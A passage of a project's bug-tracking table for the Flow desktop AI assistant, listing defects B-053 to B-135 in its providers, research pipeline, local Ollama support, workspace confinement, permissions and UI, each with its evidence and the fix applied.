| B-053 | P1 | Providers | Every tool-using request to current OpenRouter models without a `temperature` parameter (Claude 5.x, GPT-5 family) failed with HTTP 404, reported as "could not find model": the adapter always sent `temperature`, and with `require_parameters` OpenRouter found no endpoint. Coding and research could not run on those models at all. | Live run with `anthropic/claude-sonnet-5.5`; direct request matrix (`temperature` + `require_parameters` → 404) | run | Fixed (Phase 9: parameters the model's catalogue entry does not list are left out; the 404 now quotes OpenRouter) | 9 |
| B-054 | P3 | Logs | Every desktop launch logged "session storage could not be opened" plus an unhandled `RuntimeError`: the startup transport check closes its socket before the server's reply, and that disconnect was caught as a storage failure. | Fresh-clone boot check log | run | Fixed (Phase 9: a disconnect during setup closes quietly; `test_ws_client_leaving_during_setup_is_not_a_storage_error`) | 9 |
| B-055 | P3 | Eval | The research eval labelled every run "limited sources" when no search profile was passed, though the DuckDuckGo fallback was searching the web. | `evals/research/score.py` | code | Fixed (Phase 9) | 7.10 |
| B-056 | P2 | Settings | Below 820px Settings had no way to change section: the media query showed the section picker, but a later base rule of equal specificity hid it again, and two other narrow-width overrides in the same file were cancelled the same way. | `after-phase9/360-light/20-settings-providers.png` (no picker); `styles/media-order.test.ts` against the old file | run | Fixed (Phase 9: the 820px block moved after the base rules; the guard test covers every stylesheet) | 9 |
| B-057 | P2 | Research | A research run's time budget was checked only between steps, so a model call that never returned could hold the run open indefinitely. (The live run that prompted this turned out to be B-059, an event-loop freeze, which no deadline can interrupt.) | `test_the_time_budget_interrupts_a_model_call_in_flight` (a worker whose model never answers) | code | Fixed (Phase 9: each worker cancels itself when the run's time budget runs out, interrupting a call in flight; verified against a real Ollama client and a server that never answers: returns in 1 s and closes the connection) | 7.2 |
| B-058 | P2 | Providers | Ollama was asked to reserve the model's maximum context on every call (262,144 tokens for qwen3.5): discovery stores the maximum in the profile and the adapter sends it as `num_ctx`, though a conversation never holds more than the Settings limit (32k by default). Ollama allocates the whole window up front, 6.8 GB for a 2B model on CPU, which made local calls slow and memory-heavy. | `ollama ps` during the live run; `test_ollama_reserves_only_the_context_a_request_can_use` | run | Fixed (Phase 9: the client is built with the conversation's context limit) | 2.8 |
| B-059 | P2 | Runtime | Twice, a resumed research turn on local Ollama froze the backend's event loop for exactly 44 minutes, starting about a second after a worker read a large page (doc.rust-lang.org release notes, 1.1 MB). The evidence that the event loop itself was blocked:
- nothing was logged;
- httpx's 90 s read timeout and the B-057 deadline never fired;
- Ollama's log shows the two worker requests held open, with no output, until 44m0s.

Ruled out offline:
- the page itself: extraction 3.6 s, the full server 10.7 s;
- the same stop-and-resume sequence with two parallel workers through the real server (longest loop block 0.43 s);
- writes to stdout (none);
- the vector store (not in use). | `qa-artifacts/live/20261011-133148` and `20261011-212455`; Ollama `server.log` (two `/api/chat` 500s at 44m0s and 44m47s) | run | Closed (2026-11-05): **the computer was asleep, and the event loop was not stuck.** The Windows System log shows the first run's laptop asleep from 13:42:59 to 14:27:08 (Sleep Reason: Battery) and the second's in standby from 21:32:51 to 22:16:51 (lid), both about 44 minutes. That is why nothing was logged and no timeout fired: nothing was running. The two stall dumps recorded since (2026-10-26 and 2026-10-31) match lid-closed standby to the second, with the main thread idle in `_poll`. The run folders named here no longer exist, so the first two rest on their names and the log's times. The watchdog now tells the two apart (B-176). What was tried before that: not reproducible offline. A stall watchdog was added to record the cause on the next occurrence. When the event loop stops responding for 30 s, it writes every thread's stack to `logs/stall-*.log`, and it logs the stall to `backend.log` when the loop recovers (`app/stall_watchdog.py`). The live driver was hardened too: it drains the backend's stdout, bounds its WebSocket close, and records a timed-out turn instead of hanging. Owner re-testing on Ollama. Second review (2026-10-17): the frozen run's cached page (1,158,189 bytes) extracts in 3.9 s on its own, in a worker thread, so the extractor is not the freeze; `save_note`'s excerpt check (a substring test), source registration, the persistence writes, the token estimate and the redaction patterns are all linear and either off the event loop or release the GIL. The watchdog's stack dump is still the way to find it. | 7.9 |

Found by the final review against the spec and remaining_work.md (2026-10-13):

| ID | Sev | Area | Defect | Repro / evidence | Verified | Status | Task |
| ----- | --- | -------- | ------ | ---------------- | -------- | ------ | ---- |
| B-060 | P2 | Usage | The Anthropic price table was out of date: Claude Sonnet 5.5 cache reads were billed at $0.20 per million tokens instead of $0.10, and Claude Haiku 5.5 was missing, so its cost showed as unknown. The `claude-haiku-4-5` alias did not match its dated entry either. | `backend/app/usage.py` against platform.claude.com pricing (2026-10-13) | tool | Fixed (2026-10-13: table refreshed and dated; Haiku 5.5 bills a whole call at its higher rates once the prompt, cached input included, passes 100,000 tokens; `test_usage_ledger.py`) | 2.9 |
| B-061 | P3 | Permissions | Refusals for a tool set to Deny blamed the capability ("the 'filesystem_read' capability is denied for this workspace"), and for a tool with no capability read "the 'None' capability"; the Ask prompt and its rejection said the same. | `test_tool_permissions.py::test_a_tool_with_no_capability_is_denied_and_asked_about_plainly` against the old registry | code | Fixed (2026-10-13: the message names the per-tool setting and where to change it) | 2.7 |
| B-062 | P3 | Reliability | Eight exception handlers dropped the error without a log line: reading the audit and memory settings, the privacy settings (failing closed), the document library, the claim judge, both credential-store probes, and the Windows job that caps the PDF reader's memory (which then ran uncapped without a word). | `api_v1.py`, `ws.py`, `research/verify.py`, `settings/secrets.py`, `tools/research/fetch_page.py` | code | Fixed (2026-10-13: each logs with its traceback; behaviour unchanged) | 1.8 |
| B-063 | P3 | Trace | A tool card showed its approval decision as the audit code ("policy allow · policy", "approved session · session"). | `ToolCallCard.tsx` | code | Fixed (2026-10-13: "Allowed by your permission settings", "Approved for this session" and so on; `ToolCallCard.test.tsx`) | 5.9 |
| B-064 | P2 | Layout | With the artifact panel, the tool output or the sidebar closed, the remaining panel kept its shared default size (62, 72 or 81) instead of 100, so React warned "Invalid layout total size" on every load of a development build and the layout relied on the library's correction. Production builds hide the warning. | First dev-mode console pass (`npm --prefix e2e run test:dev`) | run | Fixed (2026-10-13: a lone panel defaults to 100; the dev-mode pass is now part of `scripts/verify.py --browser`) | 3.7 |
| B-065 | P3 | Hygiene | Rule violations outside the application code: 25 `# type: ignore` comments in backend tests, two `console.log` debug lines in an e2e spec, static inline styles in three components (spacing in px, a fixed width), and 36 npm dependencies declared with `^` ranges. | grep; `package.json` | tool | Fixed (2026-10-13: typed casts; logs removed; styles moved to the stylesheets on tokens; every dependency pinned to its locked version, lockfiles unchanged) | 1.2, 3.4 |

The same review found acceptance criteria that had been implemented but never tested, and added the tests. Task 2.7: per-tool decision paths, e2e "a denied tool is never run" and "allow for this session". Task 2.8: both compaction paths and the stored summary. Task 2.9: ledger sums. Task 3.2: a change survives closing and a reload. Tasks 3.7 and 9.2: a console walk of the main flows in production and development builds, and an overflow check in the screenshot matrix. Bugs B-017, B-027, B-040, B-041, B-043 and B-044 got regression tests. Chromium logs a GL-driver notice ("GPU stall due to ReadPixels") whenever the code map's renderer reads one pixel back to find the node under the pointer. The browser writes it, not the application, so the e2e problem watcher ignores exactly that message.

Found by a second review of the code itself, not the spec checklist (2026-10-17). Each runtime defect was
reproduced first in a throwaway folder; the provider defects were checked against Anthropic's live documentation
(pricing, the Opus 5.5 migration guide, thinking) on the same day.

| ID | Sev | Area | Defect | Repro / evidence | Verified | Status | Task |
| ----- | --- | -------- | ------ | ---------------- | -------- | ------ | ---- |
| B-066 | P1 | Checkpoints | Rolling back a turn that created a Windows junction (`mklink /J alias orig`) deleted the user's original files. Git snapshots the files behind a junction as if they were the folder's own, so `alias/data.txt` looked new, and the rollback removed it through `resolve_in_jail`, which follows links: `orig/data.txt` went. `git checkout` could likewise write through a link. | A junction made after a snapshot; rollback reported `removed alias/data.txt` and `orig/data.txt` was gone | run | Fixed (2026-10-17: the turn's own links are removed as links, nothing is deleted or restored through a link, and what is left in place is listed as `skipped`, also for a file held open; `test_code_runtime_phase5.py`) | 5.8 |
| B-067 | P1 | Explorer | Deleting a junction in the code explorer deleted the folder it points at. Python does not count a junction as a symlink, so the tree listed it, under the path of its target, and `_explorer_target` resolved `alias` to `orig`: delete ran `rmtree` on the real folder and rename moved it. `npm link` and workspace installs make such junctions. | `_explorer_target(root, "alias")` returned `orig` | run | Fixed (2026-10-17: the tree hides junctions; create, rename and delete refuse any path through a link with `path_is_symlink`; `test_workspace_entries.py`) | 5.2 |
| B-068 | P2 | Confinement | `os.walk(followlinks=False)` still walks into Windows junctions, so the workspace walk behind `glob`, the `grep` fallback and the code graph followed one out of the workspace: `glob` listed outside files, and the graph parsed them and answered `graph_query` with their symbols and docstrings. | A junction to an outside folder; the walk yielded `link/secret.py` | run | Fixed (2026-10-17: linked folders are pruned and file links leaving the workspace skipped; the explorer search too; `test_code_tools_phase5.py`, `test_codegraph.py`, `test_workspace_entries.py`). Checkpoint snapshots still copy files behind a junction into the app's shadow repository; rollback no longer acts through it (B-066). | 5.2, 6.1 |
| B-069 | P1 | Code tools | Every write turned a CRLF file into an LF one: `edit_file`, `write_file` over an existing file, the user's own save in the editor and a checkpoint revert (spec working rule 9). The review showed one changed line while every line changed on disk. And `read_file` reported the hash of the raw bytes while the edit tools check the hash of the text with LF endings, so on a CRLF file the hash a model was given was refused every time. | A CRLF file edited came back with LF endings; `read_file`'s hash refused by `edit_file` | run | Fixed (2026-10-17: a write keeps the file's line endings, a new file is written as given; one normalised hash everywhere; `test_fs_tools.py`, `test_api_v1.py`) | 5.4 |
| B-070 | P1 | Code tools | With ripgrep (bundled in the packaged app) `grep` printed absolute paths, such as `C:\Users\<name>\…\src\bank.py:1:…`: the user's profile path went to the model, and `read_file` refused the paths. Outside a git repository ripgrep also skipped `.gitignore` and searched `node_modules`, though the tool says it honours `.gitignore`. | `grep` in a temporary workspace | run | Fixed (2026-10-17: ripgrep runs from the workspace on a relative path with `--no-require-git` and the walk's folder exclusions, and answers exactly like the fallback; `test_code_tools_phase5.py`) | 5.4 |
| B-071 | P2 | Confinement | `resolve_in_jail` refused every Windows drive path as "an absolute path on another drive", even one inside the workspace on the same drive, the kind of path tracebacks and test output hand the model. | `read_file` on the absolute path of a workspace file | code | Fixed (2026-10-17: an absolute path inside the workspace is honoured; others are refused as outside it; `test_code_tools_phase5.py`) | 5.2 |
| B-072 | P1 | Providers | The native Anthropic adapter did not work with any current Claude model. It sent the profile temperature (0.2, not shown in the UI) whenever thinking was not explicitly on, and every model since Opus 4.7 rejects sampling parameters, so every turn, title, summary and the Test connection probe failed. Adaptive thinking was sent without `display`, which defaults to omitted on the 5.x models, so the thinking card stayed empty. A safety refusal (HTTP 200, `stop_reason: "refusal"`) read as an empty answer, and a title was asked for in 24 tokens, which a thinking model spends on thinking. | Live docs, 2026-10-17 ("Omit temperature, top_p and top_k, or leave them at their defaults: any other value is rejected") | docs | Fixed (2026-10-17: sampling only for models the Models API reports as taking a manual thinking budget; summarized adaptive thinking; `provider_refused`; 1,024 tokens for a title; `test_anthropic_client.py`, `test_agent_loop_calls.py`). Live check: the owner's key. | 2.2 |
| B-073 | P2 | Providers | OpenAI's catalogue lists no supported parameters, so the default temperature still reached models that take only their default, and every request failed. | The adapter's own comment ("GPT-5 takes no temperature") against `api.openai.com` | code | Fixed (2026-10-17: a 400 naming an optional parameter as unsupported, read from `error.param` and `error.code`, drops it for the client and sends the request again, once; `test_openai_compatible_client.py`). Live check: the owner's key. | 2.3 |
| B-074 | P2 | Runtime | The WebSocket receive loop handled only a disconnect. A frame that was not JSON text, or a storage failure handling a branch switch, a report edit or a prompt's attachments, closed the session with code 1011 and the user was told nothing. | `test_ws.py`: a text frame that is not JSON; a failing `select_branch` | run | Fixed (2026-10-17: such a frame is answered with `invalid_message`; any other failure is logged and reported as a non-fatal error, and the session continues) | 1.8 |
| B-075 | P2 | Usage | A locked or full database while recording a call's cost failed the whole turn, after the model had already answered: unlike every other write the connection makes, the ledger write was not best-effort. | `test_usage_ledger.py` | code | Fixed (2026-10-17: logged and skipped; the totals are still sent) | 2.9 |
| B-076 | P2 | Agent | Every failed tool call told the model to "fix the arguments to match the tool's schema and call it again", including a call the user's settings denied, which invited a retry of the refused tool. The circuit breaker then blamed the model ("couldn't produce a valid call") for calls the user refused. | `test_agent_loop_calls.py` | code | Fixed (2026-10-17: the hint follows how the call was decided: denied, rejected, timed out, or a failure while running; the breaker message is neutral) | 2.7 |
| B-077 | P2 | Permissions | A capability denied by a workspace override under Full auto or Auto-edit (package installs, network access…) was refused as "the agent is in read-only mode", which it was not. | `test_tool_permissions.py`: `pip install x` with `package_installation: deny` | code | Fixed (2026-10-17: refusals name the capability; every refusal, read-only mode included, is recorded as denied) | 5.6 |
| B-078 | P3 | Usage | Title calls were booked as compaction, and research workers and the claim judge as conversation, in the usage breakdown. | `test_agent_loop_calls.py`, `test_research_pipeline.py` | code | Fixed (2026-10-17: each call records what it was for) | 2.9 |
| B-079 | P2 | Chat | An error was dropped when any earlier error in the conversation had the same code and message, so the second prompt to hit a rate limit or an outage showed nothing under it. | `session.test.ts` | code | Fixed (2026-10-17: duplicates only within one turn) | 3.7 |
| B-080 | P3 | Reliability | The socket client's catch for non-JSON frames also wrapped the event handler, so an exception applying an event made the event vanish with no console error and no report. | `client.test.ts` | code | Fixed (2026-10-17: only parsing is caught; a handler failure reaches the renderer's error handler) | 1.8 |
| B-081 | P3 | Hygiene | A dead `if (!import.meta.env.DEV) return;` at the end of `setDemo`. | `store/session.ts` | code | Fixed (2026-10-17) | 1.2 |
| B-082 | P3 | Hygiene | `desktop/electron/main.cjs` carried the "Guarded by the lock" comment twice, once above `offerRecovery` where it describes nothing, and spelled the retry splash text with "..." where `loadingPage()` uses "…". | `main.cjs` | code | Fixed (2026-10-17) | 8.5 |

Checked by the same review and found sound: the SSRF guard (public addresses only, connected to the validated
address), authentication and the origin check, migration backups for both databases, conversation import
validation, attachment checks, the desktop IPC trust checks and navigation guards, the research pipeline's
cancellation and budgets, the composer's input guards, and the price table (re-checked against the live pricing
page: Sonnet 5.5 cache reads are $0.10, 0.05× input).

Found while building the code map and the research features (2026-10-17 – 18). Each was reproduced first:
by a test that failed before the fix, or, for B-089, in the production build.

| ID | Sev | Area | Defect | Repro / evidence | Verified | Status | Task |
| ----- | --- | -------- | ------ | ---------------- | -------- | ------ | ---- |
| B-083 | P2 | Research | An answer to the clarifying questions that began with a skip word ("No preference -- but it must run on Windows") counted as "skip": the pattern matched a prefix, so the answer was dropped and the plan ignored it. | `test_research_user_sources.py` | code | Fixed (2026-10-18: only a whole skip reply skips) | 7.2 |
| B-084 | P2 | Research | A follow-up the router sent to "answer from existing evidence", when none of that evidence bore on it, was answered from model knowledge and labelled unverified, instead of being researched. | `test_research_user_sources.py` | code | Fixed (2026-10-18: it is researched) | 7.2 |
| B-085 | P3 | Research | A research question's attachment references (`attachment:<id>` and the file name) were part of the text the router and the planner read, while the files themselves never reached the workers. | `pipeline.py` `_drive` | code | Fixed (2026-10-18: the question is what was typed; text and PDF attachments are sources of the run) | 7.2 |
| B-086 | P3 | Code graph | `graph_query`'s module summary removed a leading "./" with `lstrip("./")`, which strips characters, not a prefix: `.github/workflows` became `github/workflows` and matched nothing. | `graph_query.py` | code | Fixed (2026-10-17: removed as a prefix) | 6.6 |
| B-087 | P2 | Code graph | Every map request copied the whole graph and recomputed PageRank and the communities: 0.44 s per view on this repository, for every change of level or focus. | timing on this repository | tool | Fixed (2026-10-17: one frozen snapshot per graph version, analyses cached per snapshot; 0.013 s after the first view) | 6.3 |
| B-088 | P2 | Code graph | A call through an imported module (`services.search()`) linked by bare name to any `search` in the codebase, including one in another language or in a test; TypeScript path aliases (`@/x`) showed as external packages. | `test_codegraph_connections.py` | code | Fixed (2026-10-17: calls resolve through each file's imports, re-exports, tsconfig/jsconfig paths and go.mod; the bare-name fallback never crosses languages, nor from code into tests) | 6.2 |
| B-089 | P1 | Chat | In any mode, Enter pressed while a file was still uploading to a new conversation was dropped without a word, and the draft copied before the upload then overwrote the question typed meanwhile; the conversation sat on "Restoring this conversation…" with an empty box. | `acceptance.spec.ts` "a message sent while its file uploads…"; `Composer.test.tsx` | run | Fixed (2026-10-18: the send waits for the files and goes out once they are in; a refused file holds it and says so; the draft is carried from the store) | 4.4 |
| B-090 | P3 | Layout | The research options ran the full width of the panel instead of the composer's measure, a chip in the report toolbar ("Limited sources") stretched across it, and a long plan scrolled its Start button out of the run dock. | Screenshots at 1280 and 760 px, both themes | run | Fixed (2026-10-18) | 7.9 |
| B-091 | P1 | Local model | Sending a prompt to Ollama showed nothing for up to a minute: no row between the prompt and the first token, while the model loaded and read about 3,200 prompt tokens on the CPU. The screen read as frozen. | Live: first output at 49.5 s, nothing on screen before it | run, e2e | Fixed (2026-10-20): the model loads first, a `model_status` event and a waiting row say what the wait is for (ADR-036) | 3.5, 4.3 |
| B-092 | P2 | Local model | Test connection built its Ollama client without the conversation's context limit, so it loaded the model at its 262,144 maximum; the next chat request (32,768) reloaded it. | Ollama log: `-c 262144` load after Test; `provider_service.py` probe built with no `context_limit` | run, live | Fixed (2026-10-20): one `client_options` for every caller | 3.2 |
| B-093 | P2 | Local model | No request sent `keep_alive`, so Ollama unloaded the model five minutes after each use and the next message waited for a reload. | `/api/ps` `expires_at` five minutes out; no `keep_alive` in any payload | run, live | Fixed (2026-10-20): `keep_alive` -1 until Flow closes, then an unload | 3.1 |
| B-094 | P2 | Local model | The Ollama stream's 90 s read timeout ended a turn whose prompt took longer than that to read, then retried it from the start. | `httpx.Timeout(90)` on `/api/chat`; Ollama sends nothing while it reads the prompt | run | Fixed (2026-10-20): ten minutes of silence allowed | 3.5 |
| B-095 | P2 | Appearance | Every accent swatch in Settings › Appearance showed the active accent: `--accent` is resolved on `:root` and inherited, so a swatch's own `--flow-accent-*` never reached it. | Screenshot from the owner; `styles.css` `--accent` computed once | run, e2e | Fixed (2026-10-20): each swatch paints from a variable declared on itself | 4.7 |
| B-096 | P3 | Local model | A 500 from Ollama was recorded as the broad `ollama_error` instead of `provider_server_error`, unlike every other provider. | e2e B-009 against the Ollama-protocol fake | e2e | Fixed (2026-10-20): `ollama_error` is refined by failure category | 1 |
| B-097 | P2 | Research | Research workers on a local model ran three at once: each prompt's `configure_research_run` built a new `PipelineConfig` without the session's concurrency, so the default of three replaced the one ADR-036 sets, and the workers evicted each other's prompt cache. | Live: three workers "running" before the first tool call | run, live | Fixed (2026-10-20): the pipeline's concurrency is carried into each run's options | 6 |
| B-098 | P1 | Research | A worker that read the right pages but never called `save_note` (common for a 2B local model) left the run with no evidence, and the report fell back to model knowledge with wrong facts. | Live: 6 pages read, 0 notes, "No source could be read and quoted" | run, live | Fixed (2026-10-20): the best verbatim passages of the pages it read are kept as its notes (ADR-038) | 6 |
| B-099 | P2 | Research | Any failed `fetch_page` -- one page refused by its robots.txt -- announced that web verification was unavailable for the whole run and relabelled its basis. | Live: the notice after an aph.gov.au robots refusal | run, live | Fixed (2026-10-20): only a failed search raises it | 6 |
| B-100 | P2 | Research | DuckDuckGo blocked the burst of queries parallel workers sent, and every later query in the run failed at once: the adapter had no pacing and no retry, and workers repeated the identical failing query. | Live: 28 of 29 searches "rate-limiting automated queries" | run, live | Fixed (2026-10-20): paced two seconds apart; a rate-limited query waits and asks again; a still-blocked DuckDuckGo is left alone for a minute, and its failures name the key-free alternatives | 6 |
| B-101 | P3 | Research | A worker repeated one successful search five times and read none of its results until its turns ran out, each repeat querying the engine again. | Live: the same query five times in worker 2 of the third Quick run | run, live | Fixed (2026-10-20): a repeat in the same worker points to its results and fetch_page; a failed search may still be asked again | 6 |
| B-102 | P2 | Security | An Ollama that Flow starts was given the backend's whole environment, including the launch token `FLOW_AUTH_TOKEN` and any provider key set in it; every other subprocess gets the credential-scrubbed environment. | `ollama_runtime.py` built it with `dict(os.environ)`; a stand-in server printed the token | run | Fixed (2026-10-22): `scrubbed_environment()`, Ollama's own `OLLAMA_*` settings kept | 3.1 |
| B-103 | P3 | Local model | A server Flow started that took over 30 s to answer was started a second time; the first was no longer tracked and outlived Flow. | A stand-in that never answers was started twice | run | Fixed (2026-10-22): a live server Flow started is waited for again, never started twice | 3.1 |
| B-104 | P3 | Local model | For an IPv6 loopback address (`http://[::1]:…`) Flow passed `OLLAMA_HOST=::1:port`, which Ollama cannot split into address and port. | A stand-in printed `::1:11436` | run | Fixed (2026-10-22): the host is bracketed | 3.1 |
| B-105 | P3 | Local model | On Linux and macOS, stopping Flow's Ollama at exit could take 18 s (a 3 s unload, a 10 s grace, a 5 s kill), past the desktop's 15 s wait, after which the server, in its own session, was left running. | `process_tree.py` defaults against `main.cjs` `BACKEND_GRACEFUL_SHUTDOWN_MS` | run | Fixed (2026-10-22): the stop uses the unload's 3 s bound | 3.1 |
| B-106 | P2 | Coding | The repository-map setup, shared by the read-ahead and the first turn since ADR-036, kept a failure and re-raised it on every later turn of the conversation; before, one turn failed. | A failing hook failed both of two prompts | run | Fixed (2026-10-22): the map is optional; a failure is logged and the conversation goes without | 3.4 |
| B-107 | P3 | Research | The repeat-search guard (B-101) lasted as long as the tool: one worker, but the whole conversation in chat, coding and single-loop research, so after an edit, a regenerate or a compaction it pointed at results no longer in view, and the query could never be searched again. | The second turn of one loop never reached the engine | run | Fixed (2026-10-22): the guard lasts one turn (`TurnScoped`); a worker's run is one turn | 6 |
| B-108 | P3 | Research | A worker could keep five quotes from pages it read but did not quote, against ADR-038's four: the cap was checked only between pages. | Pages yielding 1, 1, 1 and 2 quotes kept 5 | run | Fixed (2026-10-22): each page takes only what remains of the worker's four | 6 |
| B-109 | P3 | UI | Settings described the Code graph section as "graphify indexing", and the "no graph" chip told users to install graphify, which Flow has not used since ADR-029; the Linux package description still named vLLM. | `settingsSections.ts`, `CapabilityChips.tsx`, `electron-builder.yml` | code | Fixed (2026-10-22): each says what Flow does now | final review |
| B-110 | P3 | Docs | ARCHITECTURE.md, workflow.md, UBUNTU.md and README's run status still described vLLM, Perplexica, graphify, three providers, the old single research loop and the 2026-09-26 run; ARCHITECTURE called the scrubbed environment an allowlist; UBUNTU.md named the wrong toolchains; FINAL_REPORT had a placeholder commit and a missing review row. | Each document read against the code | code | Fixed (2026-10-22) | final review |
| B-111 | P3 | UI | Under the research composer, each depth and report description wrapped away from its select, and Sources and Budgets trailed onto their own lines, at every width; the attach icon sat 6 px right of the text's edge in every mode. | Owner's report; screenshots at 360, 768 and 1280 px | run | Fixed (2026-10-22): the controls on one row, their descriptions on the line below, all on the box's text edge | 4 |
| B-112 | P2 | Local model | On a computer with a discrete GPU beside an integrated one, the `OLLAMA_IGPU_ENABLE=1` Flow gives its Ollama could put the model on the integrated GPU: Ollama picks the device reporting the most free memory, and an integrated GPU reports the RAM it shares. Ollama issue #16667 measured that placement about 9× slower than CUDA. A turn arriving while the server started could also load onto a server about to be replaced. | A stand-in listing an iGPU and a discrete GPU kept the flag; ADR-036 was measured on an iGPU-only machine | run, live | Fixed (2026-10-24): a server whose device discovery lists a discrete GPU beside the iGPU is started again as Ollama is by default; every caller waits for a start under way. Live: the restart on the same port with the real `ollama serve` | 3.1 |
| B-113 | P2 | Security | New npm advisories: DOMPurify ≤ 3.4.16 (critical; the renderer, through mermaid), Zod < 4.6.6 (high; the WebSocket decoder), Electron ≤ 43.8.0 (high; the shell trusted compromised eMudhra intermediates), and in the tools Vite ≤ 8.1.5, Vitest < 4.1.12, undici and fast-uri. | `npm audit`: 6 in frontend, 6 in desktop | tool | Fixed (2026-10-24): DOMPurify 3.4.17, Zod 4.6.7 (the decoder on Zod 4's API), Electron 43.8.3, Vite 8.1.6, Vitest 4.1.12, undici 6.29.1 / 7.30.1, fast-uri 3.1.9; 0 advisories | 8.4 |
| B-114 | P2 | Security | New Python advisories: pypdf 6.19.0 (it parses PDFs fetched from the web), certifi 2026.6.17, filelock 3.31.0, Pillow 12.3.0, and in the build tools setuptools 83.0.0 and virtualenv 21.14.5. | `scripts/audit-python.py`: 61 in 6 packages | tool | Fixed (2026-10-24): pypdf 6.21.2, certifi 2026.10.23, filelock 4.2.4, packaging 26.3, setuptools 84.2.1, virtualenv 21.14.13. Pillow stays 12.3.0, an accepted exception listed by ID: 13.0, its only fix, is refused by fastembed 0.8 and 0.9, and no user's image reaches Pillow (no Flow module imports it, fastembed's image models are unused, the PDF export escapes all text) | 8.4 |
| B-115 | P3 | Legal | `THIRD_PARTY_NOTICES.txt` left out pywinpty 3.0.5, which the Windows backend ships for the terminal. | The regenerated file adds it | tool | Fixed (2026-10-24): regenerated from the release environment | 8.4 |
| B-116 | P3 | UI | From 900 to 1100 px (the desktop window's smallest sizes, and about what a 1366 px screen at 125% gives) the coding top bar ran out of room: the workspace name was cut to its first letter, "no git" and the palette's "Ctrl K" each wrapped onto two lines, and the model name was squeezed out. | Measured in the e2e harness at 900 – 1180 px, chat and coding conversations | run | Fixed (2026-10-24): nothing in the bar wraps; under 1200 px of bar the coding switcher shows icons only, under 1000 px the palette button its icon and key (container queries); every control stays in the bar | 3 |
| B-117 | P3 | Reliability | A turn reserves its run ID before writing the run's row, and an event sent in between (a code-graph update in a new coding conversation) failed the run log's foreign key, logged with a traceback once per e2e run. Code-graph events were also stored with runs, so a reconnect's replay could wind the graph back to an old state. | e2e logs: `FOREIGN KEY constraint failed` in run event persistence; a test reproduced both | run | Fixed (2026-10-24): code-graph events are connection events; a run's events are stored only once its row exists | 2 |
| B-118 | P2 | Chat | When a first attachment created the conversation, the composer moved to its draft empty and got the typed question back a frame later. An Enter in between neither sent nor queued the question and said nothing, so it sat in the box unsent. | The development-build e2e run: the upload acceptance test failed on a cold start, 1 of 5 repeats; a composer test reproduced the empty box | run | Fixed (2026-10-24): the draft moves in the same render as the context; the e2e test passed 15 of 15 from a cold start | 4 |
| B-119 | P2 | UI | The chat home's Projects section had no width or centring, so it spanned the whole window: "Projects" against the left edge, the form against the right. | The owner's screenshot (2026-10-25) | owner | Fixed (2026-10-25): a card on the home's own column, with a one-line description and empty state | 3 |
| B-120 | P2 | UI | `.secondary-action` was used by eight buttons (Projects' Create, the conversation export and Cancel, the terminal restart, the Workbench stop, Chat settings, `<Button>`'s default variant) and defined nowhere: each rendered as a bare browser button, and Create's icon and label stacked. `.settings-empty` had no rule either. | The screenshot, then a scan of every static class name | owner | Fixed (2026-10-25): rules for both; `class-rules.test.ts` fails whenever a component names a class no stylesheet defines | 3 |
| B-121 | P2 | Chat | Toggling Think in an open conversation saved the choice and then reconnected, which reset the store and replayed the transcript: the chat blanked and redrew on every click. | The owner's report; measured in the e2e harness | owner | Fixed (2026-10-25): the choice rides on each prompt (`PromptMessage.thinking`) and applies to that turn; a measured toggle mid-conversation moves nothing on screen | 4 |
| B-122 | P2 | Agent | `write_file` overwrote an existing file the agent had never read, or that the user had edited since it read it, so their work was lost. | Review against Claude Code's harness | review | Fixed (2026-10-25): a per-conversation read ledger; overwriting needs a read (or a matching hash) of the current content, and an edit from a stale view is refused | 5 |
| B-123 | P3 | Agent | Nothing stopped a small model calling the same tool with the same arguments over and over until the turn budget ran out. | Review; seen on local models | review | Fixed (2026-10-25): a third identical call with nothing changed in between is not run, and the model is told why | 5 |
| B-124 | P3 | Agent | An answer cut off by the output limit ended the turn mid-sentence: neither provider reported the truncation. | Review | review | Fixed (2026-10-25): `StopReason` `max_tokens` from both providers; the answer is continued up to twice into the same message | 5 |
| B-125 | P3 | Agent | A reply with no text and no tool call (a small model that spent it all thinking) ended the turn with a blank bubble. | Review; seen on local models | review | Fixed (2026-10-25): asked for once more, then ended with a stated reason | 5 |
| B-126 | P3 | Agent | Tool arguments a small model wrapped in a code fence, ended with a trailing comma, or sent as a JSON string were refused outright, and a misspelled tool name got no suggestion. | Review | review | Fixed (2026-10-25): those wrappers are undone before the strict schema check; the closest tool name is suggested | 5 |
| B-127 | P2 | Research | An unexpected exception in one research worker escaped `asyncio.gather` and failed the whole run while the other workers kept going. | Review | review | Fixed (2026-10-25): it is that worker's failure, logged and reported on its sub-question; cancellation still propagates | 5 |
| B-128 | P3 | Chat | With Think on, an answer continued after the output limit (B-124) streamed the continuation's thinking between its two halves, though the transcript saves it as one message. | Re-reading this round's code before release; a scripted model that thinks before each part | review | Fixed (2026-10-26): a continuation forwards no thinking, so the live view matches the saved message | 5 |
| B-129 | P3 | Chat | Two quick Think clicks sent both saves at once, so the server could keep the first and reopen the conversation with the opposite of the button. | Re-reading B-121's fix; a test holding the first save open | review | Fixed (2026-10-26): saves go one at a time in click order, and a failed earlier save leaves a later choice alone | 2 |
| B-130 | P3 | Settings | Custom pricing, moved to Settings → Usage, offered Ollama models, which cost nothing, and its "Use catalog prices" button had no style. | The Usage screenshots at 1920 px; no test covered it | review | Fixed (2026-10-26): API models only, with a pointer to Providers when there are none, set out like the other sub-sections | 3 |
| B-131 | P1 | Research | The staged engine (ADR-040) searched, extracted and looked up papers without the tool registry, so a Permissions "deny" for network tools no longer stopped research. | Porting the old pipeline's deny test to the engine | code | Fixed (2026-10-30): the pipeline turns the engine's network off under "deny"; the answer says why | owner review |
| B-132 | P2 | Research | A follow-up routed to "answer from earlier evidence" matched unrelated notes: relevance counted "the", so one shared stopword passed the bar and the question was never researched. | `test_an_evidence_follow_up_with_nothing_relevant_is_researched` | code | Fixed (2026-10-30): earlier notes are scored on the question's keywords | owner review |
| B-133 | P2 | Research | The evidence step saw only a source's first 60 sentences and first 2,400 characters, so the answer deep in an attached file or a fully read page never reached it. | A test file with the answer at sentence 82 | code | Fixed (2026-10-30): long sources keep the sentences that best fit the question, in reading order | owner review |
| B-134 | P3 | Research | A citation tag that matched no evidence was dropped but left its space ("a rotating hole ."), also when the space and the tag streamed in different chunks. | The engine's event trace | code | Fixed (2026-10-30): the space goes with the tag; the stream holds a trailing space until it knows | owner review |
| B-135 | P3 | Research | A page fetch_page had already stored was stored and announced again by the engine, so the Sources tab showed it twice. | `test_ws_research_sources` | code | Fixed (2026-10-30): a page read in this run with the same text is reused | owner review |
